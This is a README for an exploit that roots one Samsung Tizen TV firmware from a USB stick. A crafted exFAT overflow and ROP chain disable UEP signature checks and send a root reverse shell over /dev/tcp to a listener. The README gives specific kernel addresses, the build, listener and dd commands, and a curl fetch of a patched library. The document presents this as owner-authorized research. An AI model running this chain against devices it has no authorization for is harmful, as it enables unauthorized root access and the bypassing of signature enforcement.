# samsung-un40n5200-usb-root

One-plug USB root and volatile UEP patch for the **Samsung UN40N5200AFXZA**
(`18_KANTS_FHD`, firmware **T-KTSNAKUC-1350.7**, Tizen 4.0, Linux 4.1.10).

This repository is a clean, source-only extraction of an owner-authorized
research project on one UN40N5200. It is **not affiliated with or endorsed by
Samsung**. It does not contain Samsung firmware, Samsung binaries, device keys
or certificates, or DRM/streaming bypasses.

## Purpose and intended use

This is personal, owner-authorized research on a TV I own: understanding and
controlling firmware updates, blocking ads/telemetry with a local hosts
overlay, and documenting a reproducible port for this exact model/firmware.
Nothing here is intended for unauthorized access to devices you do not own, or
for bypassing paid services, content protection/DRM, or piracy. No firmware or
proprietary binaries are redistributed.

Rooting or modifying your own device can void its warranty and may have legal
or terms-of-service implications that vary by jurisdiction. Read the
compatibility, risk and warning sections before using anything here; it is
provided as-is, for research and education, at your own risk.

## Tested target

| Field | Value |
|---|---|
| Model | Samsung UN40N5200AFXZA (40" N5200, 2018/2019 family) |
| Platform | `18_KANTS_FHD` |
| Firmware | `T-KTSNAKUC-1350.7` (build `T-KTSNAKUC-REL-202408012318`) |
| Kernel | `Linux version 4.1.10 ... #1 SMP PREEMPT Tue Jun 18 20:41:02 UTC 2024` |
| Architecture | ARMv7 (Kant-S / Novatek) |
| Boot media | Cold boot with the USB stick inserted (media scanner runs automatically) |
| Root shell | Reverse TCP shell `/dev/tcp/<PC>/4445` (base port + 1) |

**Validated on one physical unit only.** Read [Firmware compatibility](#firmware-compatibility)
and [docs/ADAPTING.md](docs/ADAPTING.md) before trying another TV or firmware.

## What it does

1. A crafted exFAT filesystem on partition 1 overflows `ffsReadDir()` in the
   TV's shipped `exfat_core.ko` while the media scanner enumerates the USB root.
2. The overflow drives a short ROP chain in kernel mode and copies a stage into
   unused memory at the end of the `PreInit.ko` module mapping (a fixed address
   on this firmware).
3. The stage sets the kernel UEP status variable `s_uepStatus` (writable
   `.data` at `0xc05c5cdc`) to `0`, flushes the cache, and calls
   `call_usermodehelper("/bin/bash", ["bash", "-c", cmd], NULL, 0)`.
4. The bash command optionally sources `/opt/dsh/root_boot.sh` as root, then
   connects a root shell back to the listener on port **4445**.
5. The corrupted exFAT worker thread is parked forever on
   `schedule_timeout_uninterruptible()`. This keeps the kernel alive but leaves
   the exFAT mount deadlocked (see [Important warning](#important-warning-deadlocked-usb-mount)).

Nothing is written to the TV firmware or rootfs. Root and the UEP patch exist
in RAM only and must be re-triggered by a cold boot with the stick inserted.
There is no DRM/content-protection bypass here.

## Why this TV needed its own port

Other Samsung Tizen root projects did not work out of the box on this unit:

- **SDB / archive-launcher routes** (`samsung-tv-root`, `free-samsung-tv`)
  target newer Tizen builds and/or rely on developer-mode tricks that a retail
  2018 Tizen 4.0 TV blocks (`sdb shell` is disabled, `sdb root on` returns
  `Permission denied`; SDB only installs/launches apps).
- **T-MSMDEUC / Kant-M2 USB exploit repos** (`samsung-tv-usb-root`,
  `samsung-tv-usb-root-kant-m2`, upstream `kant-s-usb-root` profiles) use
  gadget addresses, module layouts and UEP handling for different kernel
  binaries. Addresses are not portable across builds.
- On this kernel, `.text` is read-only (Novatek MAU/ntkMP), so early text-cave
  stages faulted silently; the working chain uses slack at the end of the
  `PreInit.ko` module mapping instead.
- On `T-KTSNAKUC-1350.7`, the kernel UEP enable flag is `s_uepStatus` at
  `0xc05c5cdc` in writable `.data` (its verifier function
  `SfdUepVerifyFileSignature` is at `0xc01c1514`; patching `.text` directly
  was silently ineffective on this read-only-text kernel). The UEP script
  library is Thumb-2 and is patched separately from a copy of your own TV's
  `/lib/libkUEPUser.so`.

See [docs/TECHNICAL.md](docs/TECHNICAL.md) for the tested chain and
[docs/ADAPTING.md](docs/ADAPTING.md) for porting.

## Firmware compatibility

**Same exact firmware/kernel build:** expected to work, because every address,
gadget, stack offset and module layout used here is a property of that binary.
The exploit is still only physically verified on one UN40N5200AFXZA.

**Same model, different firmware version:** probably **will not work** without
a port. The exFAT bug may still exist, but gadgets, stack offsets, PreInit
  module layout and the UEP status variable address will likely differ. Other models that
ship the byte-identical `T-KTSNAKUC-1350.7` kernel/platform may also work, but
verify the identity first:

```sh
# from a root shell or from a firmware dump / TV info
cat /proc/version
cat /proc/cmdline
cat /etc/tizen-release 2>/dev/null
cat /proc/modules | head
# LAN: http://<TV-IP>:8001/api/v2/  -> model, modelName, resolution
```

If any kernel build line, gadget address or `PreInit` layout differs, follow
[docs/ADAPTING.md](docs/ADAPTING.md). This is not a generic Tizen 4.0 root.

## Build

Requirements:

- Python 3.8+ (standard library only)
- GNU ARM binutils (`arm-none-linux-gnueabihf-as` and
  `arm-none-linux-gnueabihf-objcopy`). On Debian/Ubuntu:
  `sudo apt install binutils-arm-linux-gnueabihf`; or use the ARM GNU
  toolchain. The scripts search `ARM_BIN`, `PATH`, then `tools/arm/`.
- A USB stick of at least 128 MB (the image is 80 MiB; **everything on the
  stick is erased**)
- `nc`/`ncat` (or any TCP listener) on the PC

```sh
ARM_BIN=/usr/bin python3 tools/make_boot_img.py \
  --host 192.168.1.50 --port 4444 --out-dir out --force
```

`--host` must be the PC's LAN IP reachable by the TV. The stage connects to
`--port` + 1 (default **4445**). The script builds:

- `out/usb.img` — 80 MiB raw image: MBR, p1 exFAT trigger at LBA 2048
  (8 MiB), p2 empty FAT32 proof volume at LBA 18432 (64 MiB)
- `out/build/stage.S` — readable generated stage assembly
- `out/build/stage.bin`, `cave.bin`, `p1.img`, `p1.img.gz`

It verifies the crafted exFAT entry set, the injected cave blob and the
non-zero-halfword constraint before writing the image.

## Flash and run

1. Start the listener on the PC **before** booting the TV:
   ```sh
   nc -lvnp 4445
   ```
2. Write the image to the USB stick (this destroys the stick's contents):
   ```sh
   # Linux/macOS
   sudo dd if=out/usb.img of=/dev/sdX bs=4M conv=fsync status=progress
   ```
   On Windows use Rufus/balenaEtcher in DD/image mode, or WSL `dd` to the
   physical disk. Do not copy files onto the stick manually.
3. Turn the TV **fully off** (not merely standby), insert the stick, and power
   on. The exploit fires when the TV's media scanner reads p1 during boot.
4. Wait roughly 90–120 seconds for boot and network, then up to another minute
   for the reverse shell. The listener should show:
   ```
   KANT-SHELL uid=0
   sh-3.2#
   ```
5. Verify root and the UEP patch:
   ```sh
   id
   cat /proc/version
   # upload a test ARM ELF from your PC with curl/busybox/wget, chmod +x, run it
   ```

If the shell never arrives: keep the stick inserted, power-cycle the TV, check
that the PC firewall allows inbound TCP 4445, and confirm `--host` is the PC IP.
If you are porting to a different firmware, see [docs/ADAPTING.md](docs/ADAPTING.md).

## Important warning: deadlocked USB mount

The parked exFAT worker thread holds the exFAT mutex forever. After the trigger
fires, **any new `statfs`/`readdir`/`open` on `/opt/media/USBDriveA1` hangs in
D-state**. From the root shell, never run:

- `df` with no arguments, `du /opt`, `mount` with no arguments,
  `ls /opt/media/USBDriveA1`, or recursive commands over `/opt`
- `bash /path/to/unsigned-script.sh` before UEP is patched (the UEP script
  check walks `/opt/media` and hangs the same way)

Safe to inspect: `cat /proc/mounts`, `df -h / /opt /tmp /run`,
`cat /proc/version`, explicit paths outside `/opt/media`.

The rootfs `/` is read-only VDFS; `/opt` (`/dev/mmcblk0p21`) and
`/mnt/systemrw` are read-write. Bind mounts work over read-only rootfs files.

## Optional on-TV kit

Everything in `files/` is optional; the exploit works without it.

- `files/root_boot.sh` — sourced automatically by the stage if copied to
  `/opt/dsh/root_boot.sh`: bind-mounts overlays from `/opt/dsh/overlay/`
  (`hosts`, patched `libkUEPUser.so`, optional `targets` list), creates
  `/opt/backup/OS_UPGRADE_FLAG`, stops/runtime-masks firmware update units,
  starts optional Dropbear SSH on 2222 if `/opt/dsh/bin/dropbear` exists, and
  starts optional `/opt/dsh/bin/dsh-httpd`.
- `files/hosts` — starter ads/ACR/telemetry/OTA sinkhole list for the
  `/etc/hosts` overlay. Sources/credit in `NOTICE.md`; review for your region.
- `tools/patch_uep_lib.py` — patches **your own** copy of the TV's
  `/lib/libkUEPUser.so` so bash also accepts unsigned script files. The
  proprietary library is not included. Example:
  ```sh
  # on TV (root shell)
  cp /lib/libkUEPUser.so /opt/dsh/overlay/libkUEPUser_orig.so
  curl -s -o /opt/dsh/overlay/libkUEPUser_patch.so \
       http://<PC>:4460/files/libkUEPUser_patch.so   # after patching on PC
  ```
- `files/owner-hook.sh` + `files/owner-hook.service` — example **owner-level**
  systemd user hook (`~/.config/systemd/user/`) that keeps ad/ACR/telemetry
  services dead, re-applies privacy vconf values, stops update units, and
  auto-launches Free My TV. Review before use; adapt app/unit names to your
  installed apps. It requires no root once installed.
- Dropbear SSH is not bundled. A static ARMv7 `dropbear` + `dropbearkey` can
  be placed at `/opt/dsh/bin/`; keys belong under `/opt/dsh/dropbear/` and
  `authorized_keys` in `/opt/dsh/overlay/authorized_keys`. Generate your own
  keys; never publish private keys or `authorized_keys`.

## Repository layout

```
README.md                 this file
LICENSE                   AGPL-3.0-only
NOTICE.md                 credits, provenance, third-party notes
docs/TECHNICAL.md         tested chain, addresses, stage/UEP details
docs/ADAPTING.md          how to port to another firmware/model
tools/build_stage_boot.py kernel stage builder (UEP patch + UMH + shell)
tools/build_cave_blob_mod.py  PreInit-slack ROP blob builder
tools/make_boot_img.py    end-to-end USB image builder
tools/mk_trigger.py       from-scratch crafted exFAT trigger builder
tools/make_proof_volume.py empty FAT32 p2 builder
tools/build_usb_kant.py   MBR + p1/p2 image assembler
tools/patch_uep_lib.py    patch your own libkUEPUser.so
files/root_boot.sh        optional root boot hook
files/hosts               ads/ACR/OTA sinkhole starter list
files/owner-hook.sh/.service  optional owner-level hook example
```

## Legal / responsible-use note

For TVs you own. Rooting/modifying your own device may void warranty or
violate Samsung's EULA/ToS. Distributing anti-circumvention tooling can carry
DMCA §1201 or similar exposure in some jurisdictions; security-research
exemptions are limited. This repository contains only original/adapted source
code and no Samsung firmware or binaries. It does not bypass DRM or enable
access to paid content. This is not legal advice; consult a lawyer if you plan
to redistribute or use it commercially.

## License

AGPL-3.0-only. This is a derivative work of the AGPL-3.0-only upstream
projects listed in [NOTICE.md](NOTICE.md). Include this LICENSE, NOTICE.md and
the full corresponding source when redistributing.
